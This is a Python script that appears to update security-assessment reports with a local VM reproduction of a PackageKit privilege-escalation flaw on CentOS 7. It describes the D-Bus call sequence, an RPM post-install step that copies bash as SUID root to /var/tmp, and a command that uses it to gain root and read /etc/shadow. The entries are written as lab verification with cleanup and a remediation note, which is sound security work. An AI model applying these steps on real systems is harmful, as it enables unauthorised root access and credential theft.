# -*- coding: utf-8 -*-
import json, io, os

BASE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(BASE)

# ---------- 1) CVE_GAP_HUNT: update conclusion + add 6.1 ----------
p = os.path.join(BASE, 'CVE_GAP_HUNT_20261218.md')
s = io.open(p, encoding='utf-8').read()
old = u"- **阶段 II 新增 1 个待本地验证候选**：**CVE-2026-41651 PackageKit \"Pack2TheRoot\"**（TOCTOU LPE，影响 PackageKit 0.8.1–1.3.4，CentOS 7 出厂 1.1.x 版本命中；需 PackageKit 已安装 + D-Bus 可达）。最小化 centos:7 容器未装 PackageKit；完整 ISO 虚拟机是否安装需本地起 VM 验证。即便可用，仍要求先有本地 shell（阶段 I）。"
new = u"- **阶段 II 新增 1 个候选并已在本地 VM 验证可用**：**CVE-2026-41651 PackageKit \"Pack2TheRoot\"**（TOCTOU LPE，影响 PackageKit 0.8.1–1.3.4）。最小化 centos:7 容器与完整 ISO 虚拟机默认都**未装** PackageKit；在 VM 内装上 CentOS 7 base 的 `PackageKit-1.1.10-2.el7.centos` 后，非特权 `labuser(1000)` 2/2 成功拿到 `euid=0(root)`（详见 §6.1）。前提：目标装了 PackageKit（未知）+ 先有本地 shell（阶段 I）。"
if old in s:
    s = s.replace(old, new)
sub = u"""
### 6.1 本地 VM 验证（PH10-VM310-PKGKIT-01，2026-12-18 17:57–18:14 CST / 09:57–10:14 UTC，仅 VPS 本地 KVM VM，目标零请求）

- **VM 默认面**：CentOS 7.9.2009 Minimal ISO（kernel 3.10.0-1160，SELinux Enforcing）。`rpm -q PackageKit libblockdev udisks2 python3` → **全部 not installed**；`dbus` active、`/run/dbus/system_bus_socket` 666、`polkit-0.112-26.el7`、`sudo-1.8.23-10.el7_9.3`、`glibc-2.17-326`。
- **polkit 策略默认值**（`org.freedesktop.packagekit.policy`，`package-install`）：`allow_any=auth_admin`、`allow_inactive=auth_admin`、`allow_active=auth_admin_keep` —— 无本地活动会话的非特权用户拿不到授权。
- **装包（本地 VM 内，从 vault.centos.org）**：`yum -y install PackageKit python3 rpm-build` → `PackageKit-1.1.10-2.el7.centos`（+ `PackageKit-yum`、`python3-3.6.8`、`rpm-build`）。CentOS 7 base 无 `python3-gi`，因此把 PoC 的 D-Bus 调用序列（`CreateTransaction` + 同事务连发两次 `InstallFiles`，签名 `tas` = uint64 flags + array<string> files）用 python2 + `dbus-python` 复刻为 `phase10_tx/pkgkit_probe_vm.py`；`phase10_tx/pkgkit_setup_vm.sh` 以 labuser 用 `rpmbuild` 构造 `pk-dummy-1.0-1` 与 `pk-payload-1.0-1`（`%post`: `install -m 4755 /bin/bash /var/tmp/.suid_bash`）。
- **结果（labuser uid=1000，2/2 成功）**：
  - probe events：`reply1, reply2, ErrorCode 48 "Failed to obtain authentication.", Finished 2, Finished 1`
  - packagekit journal：`uid 1000 is trying to obtain org.freedesktop.packagekit.package-install-untrusted auth (only_trusted:0)` → `uid 1000 failed to obtain auth` → `yum[10957]: Installed: pk-payload-1.0-1.noarch` → `install-files transaction /6_dbbebebd from uid 1000 finished with success after 2425ms`
  - 文件：`-rwsr-xr-x. root root system_u:object_r:rpm_script_tmp_t:s0 /var/tmp/.suid_bash`
  - `su - labuser -c '/var/tmp/.suid_bash -p -c "id; head -c 24 /etc/shadow"'` → `uid=1000(labuser) gid=1000(labuser) euid=0(root) ... context=unconfined_u:unconfined_r:unconfined_t:s0` 且读出 `/etc/shadow` hash 前缀。
  - 复现说明：第一次（10:09 UTC）成功；10:11 复跑报 `ErrorCode 9 already installed`（因 pk-payload 已装）而失败；`rpm -e pk-payload` 后 10:12 复跑再次成功 → **有效成功率 2/2**（排除“已安装”干扰后的两次）。
- **SELinux 注意**：labuser 经 SSH/su 为 `unconfined_t`，与 PwnKit 相同分支（unconfined → 完全 root）。`httpd_t`（systemd nginx worker）能否执行 `rpm_script_tmp_t` 本轮**未验证**：用 `runcon system_u:system_r:httpd_t:s0` 模拟被内核 `entrypoint` 检查拒绝（AVC `denied { entrypoint }` on `bin_t`/`rpm_script_tmp_t`，连 `/usr/bin/id` 都进不去），该测试方法无效，不能据此下结论；与 PwnKit 的 `httpd_t` + `httpd_tmp_exec=off` 限制同属未闭环项。
- **证据**：`phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt`、`phase10_tx/pkgkit_probe_vm.py`、`phase10_tx/pkgkit_setup_vm.sh`。清理：删除 `/var/tmp/.suid_bash`、`rpm -e pk-payload`、VM `poweroff`（qemu 进程 0）。VM 状态变更：已装 PackageKit/python3/rpm-build，polkit 仍为漏洞版 0.112-26.el7。
- **对目标的意义**：阶段 II 新增一个**实证可用**的本地提权原语（与 PwnKit 并列），但目标是否安装 PackageKit 未知（最小化安装不带；CentOS 7 base 仓库有）。仍要求先有本地 shell（阶段 I），不改变远程入口为零的结论。
"""
anchor = u"\n---\n\n## 7. 应用层（自研 Go 网关 `/api/rcs/*`）"
if u'### 6.1 本地 VM 验证' not in s:
    if anchor not in s:
        raise SystemExit('gap hunt anchor missing')
    s = s.replace(anchor, u"\n" + sub + anchor, 1)
io.open(p, 'w', encoding='utf-8', newline='\n').write(s)

# ---------- 2) REPORT.md append 3.28 ----------
rep = os.path.join(BASE, 'REPORT.md')
r = io.open(rep, encoding='utf-8').read()
sec = u"""

## 3.28 阶段 II 新原语本地实证（PH10-VM310-PKGKIT-01）：CentOS 7.9 + PackageKit 1.1.10 上 CVE-2026-41651 "Pack2TheRoot" 非特权 → root（2026-12-18 09:57–10:14 UTC，仅 VPS 本地 KVM VM，目标零请求）

承接 §3.27 / `CVE_GAP_HUNT_20261218.md` §6：起 PH10-VM310 的 CentOS 7.9 / 3.10.0-1160 VM（SELinux Enforcing）核对 PackageKit 候选。默认面 `rpm -q PackageKit libblockdev udisks2 python3` 全为 not installed（最小化 ISO 不带）。VM 内从 vault 装 `PackageKit-1.1.10-2.el7.centos` + `python3` + `rpm-build`；polkit 默认策略 `package-install` 为 `allow_any=auth_admin / allow_inactive=auth_admin / allow_active=auth_admin_keep`。CentOS 7 base 无 `python3-gi`，用 python2 + dbus-python 复刻 PoC 调用序列（`CreateTransaction` + 同事务连发 `InstallFiles` flags=4/0，签名 `tas`）为 `pkgkit_probe_vm.py`，`pkgkit_setup_vm.sh` 以 labuser 用 rpmbuild 造 dummy/payload（`%post`: `install -m 4755 /bin/bash /var/tmp/.suid_bash`）。

结果（labuser uid=1000，2/2 成功）：probe events `reply1, reply2, ErrorCode 48 "Failed to obtain authentication.", Finished 2, Finished 1`；journal：`uid 1000 failed to obtain auth` 后仍 `yum: Installed: pk-payload-1.0-1.noarch`，`install-files transaction finished with success after 2425ms`；`/var/tmp/.suid_bash` = `-rwsr-xr-x root root system_u:object_r:rpm_script_tmp_t`；`su - labuser -c '/var/tmp/.suid_bash -p -c "id; head -c 24 /etc/shadow"'` → `euid=0(root) context=unconfined_t` 且读出 shadow hash。第一次 10:09 成功；10:11 复跑因 pk-payload 已装报 `ErrorCode 9 already installed` 失败；`rpm -e pk-payload` 后 10:12 再次成功。`httpd_t`（systemd nginx worker）可达性未验证：`runcon` 模拟被内核 `entrypoint` 检查拒绝（连 `/usr/bin/id` 都 AVC denied），方法无效；与 PwnKit 的 SELinux 限制同属未闭环项。

证据 `phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt`、`phase10_tx/pkgkit_probe_vm.py`、`phase10_tx/pkgkit_setup_vm.sh`。清理：删 `/var/tmp/.suid_bash`、`rpm -e pk-payload`、VM poweroff。判定：阶段 II 新增实证可用原语（条件：PackageKit 已安装 + 非特权本地 shell）；目标是否装 PackageKit 未知（最小化安装不带）；远程入口仍为零，root 链计数不变。
"""
if u'## 3.28 阶段 II 新原语本地实证' not in r:
    r = r.rstrip() + sec
    io.open(rep, 'w', encoding='utf-8', newline='\n').write(r + '\n')

# artifact list
r = io.open(rep, encoding='utf-8').read()
anchor_art = u"- `phase10_tx/REMEDIATION_TX.md`"
art = u"- `phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt`、`phase10_tx/pkgkit_probe_vm.py`、`phase10_tx/pkgkit_setup_vm.sh`：PH10-VM310-PKGKIT-01 本地 VM 实证 CVE-2026-41651（CentOS 7.9 + PackageKit 1.1.10，labuser→root，2/2；2026-12-18，目标零请求）。\n"
if 'pkgkit_lpe_vm310_20261218.txt`：' not in r:
    r = r.replace(anchor_art, art + anchor_art, 1)
    io.open(rep, 'w', encoding='utf-8', newline='\n').write(r)

# ---------- 3) findings ----------
fj = os.path.join(BASE, 'findings_phase10.json')
d = json.load(io.open(fj, encoding='utf-8'))
ids = {f['id'] for f in d['findings']}
if 'PH10-VM310-PKGKIT-01' not in ids:
    d['findings'].append({
      "id":"PH10-VM310-PKGKIT-01",
      "title":"Stage II local proof: CVE-2026-41651 PackageKit Pack2TheRoot on CentOS 7.9 (PackageKit-1.1.10-2.el7.centos) - unprivileged labuser(1000) 2/2 -> euid=0(root) via SUID bash in /var/tmp; PackageKit NOT installed on minimal ISO (must be present); polkit default auth_admin (auth fails) yet TOCTOU second InstallFiles still installs payload as root; httpd_t reachability untested (runcon entrypoint artifact)","ts_utc":"2026-12-18T10:14Z","target_requests":"0 (VPS-local KVM VM only; installed PackageKit/python3/rpm-build from vault, cleaned SUID+payload rpm, VM powered off)","evidence":["phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt","phase10_tx/pkgkit_probe_vm.py","phase10_tx/pkgkit_setup_vm.sh","phase10_tx/REPORT.md#3.28"]})
    d['generated_at_utc'] = '2026-12-18T10:14:00Z'
    json.dump(d, io.open(fj, 'w', encoding='utf-8'), ensure_ascii=False, indent=1)
print('findings', len(d['findings']))

# ---------- 4) HANDOVER ----------
hd = os.path.join(ROOT, 'HANDOVER.md')
h = io.open(hd, encoding='utf-8').read()
row = u"\n| PH10-VM310-PKGKIT-01 | 能力证明（本地，阶段 II 新原语） | 起 3.10 VM 验证 CVE-2026-41651 PackageKit：最小化 ISO 未装 PackageKit；装 `PackageKit-1.1.10-2.el7.centos` 后 labuser(1000) 用 python2-dbus 复刻 PoC 2/2 成功，`/var/tmp/.suid_bash`（SUID root）→ `euid=0(root)` 读 `/etc/shadow`；polkit 默认 auth_admin 认证失败仍安装成功；`httpd_t` 可达性未验证（runcon entrypoint 伪阴性） | 本地 VM 实证，目标零请求；目标是否装 PackageKit 未知；已清理 SUID/payload 并 poweroff | `phase10_tx/REPORT.md §3.28`、`phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt`、`phase10_tx/pkgkit_probe_vm.py` |"
if 'PH10-VM310-PKGKIT-01' not in h:
    anchor_row = u"`phase10_tx/CVE_GAP_HUNT_20261218.md`、REPORT §3.27 |"
    if anchor_row not in h:
        raise SystemExit('handover anchor row missing')
    h = h.replace(anchor_row, anchor_row + row, 1)
row8 = u"\n| tx 阶段 II PackageKit 候选（PH10-VM310-PKGKIT-01） | **已做（本地 VM 实证）**：CentOS 7.9 + PackageKit 1.1.10 上 labuser→root 2/2；最小化安装不带 PackageKit；httpd_t 域未测 | 无需线上动作；若运营确认装了 PackageKit，按 REMEDIATION_TX 升级 PackageKit ≥1.3.5 或移除 |"
if 'PH10-VM310-PKGKIT-01' not in h.split('## 8.')[1]:
    anchor8 = u"| tx CVE 缺口逐服务排查（PH10-CVEHUNT-01/02/03） |"
    i = h.find(anchor8)
    j = h.find('\n', i)
    if i < 0 or j < 0:
        raise SystemExit('handover s8 row missing')
    h = h[:j] + row8 + h[j:]
io.open(hd, 'w', encoding='utf-8', newline='\n').write(h)

# ---------- 5) README ----------
rd = os.path.join(ROOT, 'README.md')
r2 = io.open(rd, encoding='utf-8').read()
marker = u"\n## 21. 阶段十四（bbr 专线）"
bullet = u"\n- **PH10-VM310-PKGKIT-01（本地 VM 实证 CVE-2026-41651 PackageKit，2026-12-18 09:57–10:14 UTC，目标零请求）**：CentOS 7.9 3.10 VM 默认未装 PackageKit；装 `PackageKit-1.1.10-2.el7.centos` 后 labuser(1000) 以 python2-dbus 复刻 PoC（`pkgkit_probe_vm.py`）2/2 成功：polkit 默认 auth_admin 认证失败仍经 TOCTOU 装成 `pk-payload`，`/var/tmp/.suid_bash` SUID root → `euid=0(root)` 读 `/etc/shadow`；`httpd_t` 域未验证（runcon entrypoint 伪阴性）。已清理并 poweroff。阶段 II 新增实证原语（条件：PackageKit 已装 + 本地 shell）。\n"
if 'PH10-VM310-PKGKIT-01' not in r2:
    i = r2.find(marker)
    if i < 0:
        raise SystemExit('readme marker missing')
    r2 = r2[:i] + bullet + r2[i:]
    io.open(rd, 'w', encoding='utf-8', newline='\n').write(r2)

# ---------- 6) memory ----------
mem = u"C:/Users/austin/WorkBuddy/spaces/2026_12_15_22-01-34/.workbuddy/memory/2026-12-17.md"
block = u"""

## 2026-12-18 17:56–18:14 CST 本地 VM 验证 CVE-2026-41651 PackageKit（PH10-VM310-PKGKIT-01，目标零请求）
- 起 VPS 本地 3.10 VM（vm310_boot.sh，SSH 127.0.0.1:2222，key vm_key）：CentOS 7.9.2009 / 3.10.0-1160 / SELinux Enforcing；`rpm -q PackageKit libblockdev udisks2 python3` 全 not installed（最小化 ISO 不带）。polkit package-install 默认 allow_any/auth_inactive/auth_admin、allow_active auth_admin_keep。
- VM 内 vault 装 `PackageKit-1.1.10-2.el7.centos`、`python3-3.6.8`、`rpm-build`（base 无 python3-gi）→ 写 python2+dbus-python 复刻 `pkgkit_probe_vm.py`（CreateTransaction + 同事务 InstallFiles flags 4/0，签名 `tas` = t + as）与 `pkgkit_setup_vm.sh`（labuser rpmbuild 造 dummy/payload，%post install -m 4755 /bin/bash /var/tmp/.suid_bash）。
- 结果 2/2 成功：events reply1/reply2/ErrorCode 48 "Failed to obtain authentication."/Finished 2/Finished 1；journal `uid 1000 failed to obtain auth` 后仍 `yum Installed: pk-payload-1.0-1.noarch`（transaction success 2425ms）；`/var/tmp/.suid_bash` = -rwsr-xr-x root root rpm_script_tmp_t；`su - labuser -c '/var/tmp/.suid_bash -p -c "id; head -c 24 /etc/shadow"'` → euid=0(root) unconfined_t + shadow hash。10:11 复跑失败仅因 pk-payload 已装（ErrorCode 9），rpm -e 后 10:12 再成功。
- `httpd_t` 可达性未验证：`runcon ... httpd_t /bin/echo` 被 entrypoint 检查拒绝（连 /usr/bin/id 都 AVC denied），方法无效，不据此下结论。
- 清理：删 /var/tmp/.suid_bash、rpm -e pk-payload、VM poweroff（qemu 0）。VM 状态：已装 PackageKit/python3/rpm-build，polkit 仍 0.112-26.el7。
- 文档：`CVE_GAP_HUNT_20261218.md` §0+§6.1、REPORT §3.28+§4、findings 新增 PH10-VM310-PKGKIT-01（共 35）、README §21、HANDOVER §3.1.1/§8、memory；证据 `phase10_tx/evidence/pkgkit_lpe_vm310_20261218.txt`。
"""
m = io.open(mem, encoding='utf-8').read()
if 'PH10-VM310-PKGKIT-01' not in m:
    io.open(mem, 'a', encoding='utf-8', newline='\n').write(block)
print('done')
